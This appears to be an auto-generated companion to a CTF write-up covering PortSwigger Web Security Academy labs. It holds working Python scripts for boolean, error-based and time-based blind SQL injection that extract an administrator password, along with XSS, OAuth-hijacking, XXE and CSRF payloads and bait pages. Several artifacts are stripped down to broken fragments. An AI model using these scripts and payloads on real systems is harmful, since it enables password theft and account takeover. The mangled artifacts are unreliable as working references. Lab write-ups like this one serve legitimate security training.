# burp academy

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-E80069C71B07B3F5`
> Repository: mzet-/ctf-writeups
> Original path: Burp-Academy/burp-academy.md
> Source: https://github.com/mzet-/ctf-writeups/blob/064909ec5c7f2efd92b7d3a78744dddf7d91b8af/Burp-Academy/burp-academy.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `sql_injection`
**Platform:** Unknown
**Difficulty:** 

## Description

https://portswigger.net/web-security/sql-injection/lab-retrieve-hidden-data Payload: ' OR 'a'='a'-- Solution: https://ac621fd21eb2b0e1c082847f00be0097.web-security-academy.net/filter?category=%27%20OR%20%27a%27=%27a%27--

## Concept

https://portswigger.net/web-security/sql-injection/lab-retrieve-hidden-data Payload: ' OR 'a'='a'-- Solution: https://ac621fd21eb2b0e1c082847f00be0097.web-security-academy.net/filter?category=%27%20OR%20%27a%27=%27a%27--

## Objective

Reproduce the documented solution for burp academy and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Lab: Blind SQL injection with conditional responses
- Lab: Blind SQL injection with conditional errors
- Lab: Blind SQL injection with time delays and information retrieval
- Lab: DOM XSS in document.write sink using source location.search inside a select element

## Tools

ffuf, burpsuite, curl, wget, python, file, exiftool, git

## Phases

### exploitation: Lab: Blind SQL injection with conditional responses

https://portswigger.net/web-security/sql-injection/blind/lab-conditional-responses Solution:

```text
#!/usr/bin/python3

# (http://docs.python-requests.org/en/latest/)
import requests
from requests import get
import sys

s = requests.session()

for j in range(1,21):
    for i in range(48,122):

        payload = "sA0oQJbDuua9SbuH'+AND+ASCII(SUBSTR((SELECT+Password+FROM+Users+WHERE+Username+%3d+'administrator'),"+str(j)+","+str(j)+"))="+str(i)+"--+"
        cookie = dict(TrackingId=payload)
        r = s.get("https://0a07001f038c1271c616462c001d0021.web-security-academy.net/filter?category=Pets", headers=headers, cookies=cookie)

        if 'Welcome back!' in r.text:
            print(chr(i))
            break
```

### exploitation: Lab: Blind SQL injection with conditional errors

https://portswigger.net/web-security/sql-injection/blind/lab-conditional-errors Solution:

```text
#!/usr/bin/python3

# (http://docs.python-requests.org/en/latest/)
import requests
from requests import get
import sys

s = requests.session()

for j in range(1,21):
    for i in range(48,122):

        payload = "YHjR3e0Tqh1FkBsZ' AND (SELECT CASE WHEN (ASCII(SUBSTR(Password, "+str(j)+","+str(j)+")) = "+str(i)+") THEN TO_CHAR(1/0) ELSE 'a' END FROM users WHERE username='administrator')='a"
        cookie = dict(TrackingId=payload)
        r = s.get("https://0a3d009603a90aa2c3a970580085001c.web-security-academy.net/filter?category=Gifts", cookies=cookie)

        if r.status_code == 500:
            print(chr(i))
            break
```

### exploitation: Lab: Blind SQL injection with time delays and information retrieval

https://portswigger.net/web-security/sql-injection/blind/lab-time-delays-info-retrieval Solution:

```text
#!/usr/bin/python3

# (https://docs.python-requests.org/en/latest/)
import requests
from requests import get
import sys
import datetime

s = requests.session()

for j in range(1,21):
    for i in range(48,122):

        payload = "'%3b SELECT CASE WHEN (ASCII(SUBSTRING(Password, "+str(j)+","+str(j)+")) = "+str(i)+") THEN pg_sleep(7) ELSE pg_sleep(0) END FROM users WHERE username='administrator'--"
        cookie = dict(TrackingId=payload)
        start = datetime.datetime.now()
        r = s.get("https://0a6e00a603ca30c5c0067c0a00470033.web-security-academy.net/filter?category=Gifts", cookies=cookie, timeout=8)
        stop = datetime.datetime.now()
        elapsed = stop - start

        if elapsed > datetime.timedelta(seconds=7):
            print(chr(i))
            break
```

### exploitation: Lab: DOM XSS in document.write sink using source location.search inside a select element

https://portswigger.net/web-security/cross-site-scripting/dom-based/lab-document-write-sink-inside-select-element Notice the vulnerable code: To exploit it one needs to provide a payload via storeId query parameter that breaks out from element: https://0a8b00b603bd07f280861258007f0017.web-security-academy.net/product?productId=1&storeId= Payload: aalert(1)b

Documented artifact:

                                var stores = ["London","Paris","Milan"];
                                var store = (new URLSearchParams(window.location.search)).get('storeId');
                                document.write('');
                                if(store) {
                                    document.write(''+store+'');
                                }
                                for(var i=0;i'+stores[i]+'');
                                }
                                document.write('');

### exploitation: Lab: Exploiting cross-site scripting to capture passwords

https://portswigger.net/web-security/cross-site-scripting/exploiting/lab-capturing-passwords In order to work in real-life a victim would have to has credentials auto-fill turned on in his browser. Payload:

Documented artifact:

### exploitation: Lab: Forced OAuth profile linking

Vulnerability Vulnerable component: OAuth client application Exploitation technique: CSRF against OAuth client application Impact: OAuth client application account takeover Implementation issue in OAuth client application. The application does not contain proper nonce parameter during authorization request making OAuth flow vulnerable to CSRF attack. Successful exploitation of the flaw allows to associate attacker's controlled account on the identity provider with a victim's account on OAuth cli

Documented artifact:

  
  
  history.pushState('', '', '/')
    
      
      
    
    
      document.forms[0].submit();

### analysis: Lab: OAuth account hijacking via redirect_uri

Solution: 1. Prepare the content of exploit server: 2. Notice the OAuth2 code sent to Collaborator 3. Log in as admin: https://0a6200db0411f49482bdab9d00270000.web-security-academy.net/oauth-callback?code=O7aYu_i8eMVV6CcCQwb0-SDTRLPQ273XIKCmYiTgvrs

Documented artifact:

### exploitation: Lab: Exploiting XXE using external entities to retrieve files

https://portswigger.net/web-security/xxe/lab-exploiting-xxe-to-retrieve-files Vulnerability Exploitation Payload:

Documented artifact:
 ]>&xxe;1

### exploitation: Lab: Exploiting XXE to perform SSRF attacks

https://portswigger.net/web-security/xxe/lab-exploiting-xxe-to-perform-ssrf Payload:

Documented artifact:
 ]>&xxe;1

### analysis: Lab: CSRF vulnerability with no defenses

Target https://portswigger.net/web-security/csrf/lab-no-defenses Vulnerability Plain CSRF vulnerability. When you see a site with cookie-based sessions and there is no CSRF tokens used the good chances are the site is vulnerable. Exploitation 1. Prepare CSRF bait site with the following content: 2. Trick a victim to vist the prepared site. Mitigation Use anti CSRF mechanism offered by the web framework you're using. Alternatively, implement robust anti CSRF mechanism (e.g. CSRF tokens) by your o

Documented artifact:

  
  
  history.pushState('', '', '/')
    
      
      
    
    
      document.forms[0].submit();

### analysis: Lab: CSRF where token validation depends on request method

Target https://portswigger.net/web-security/csrf/lab-token-validation-depends-on-request-method Vulnerability An example of badly implemented anti CSRF mechanism. CSRF token is in place but it is only verified by the application on POST method processing. The application allows GETs as an alternative and does not verifies CSRF token while processing it. Exploitation 1. Prepare CSRF bait site with the following content: 2. Trick a victim to vist the prepared site. Mitigation Make sure to always v

Documented artifact:

### analysis: Lab: CSRF where token validation depends on token being present

Target https://portswigger.net/web-security/csrf/lab-no-defenses Vulnerability An example of badly implemented anti CSRF mechanism. CSRF token is in place but it is only verified by the application when it is present. Exploitation 1. Prepare CSRF bait site with the following content (note that CSRF token was removed): 2. Trick a victim to vist the prepared site. Mitigation Make sure to always verify the existance and freshness of CSRF token.

Documented artifact:

  
  
  history.pushState('', '', '/')
    
      
      
    
    
      document.forms[0].submit();

## Source

- Repository: `mzet-/ctf-writeups`
- Path: `Burp-Academy/burp-academy.md`
- Commit: `064909ec5c7f2efd92b7d3a78744dddf7d91b8af`
- URL: https://github.com/mzet-/ctf-writeups/blob/064909ec5c7f2efd92b7d3a78744dddf7d91b8af/Burp-Academy/burp-academy.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
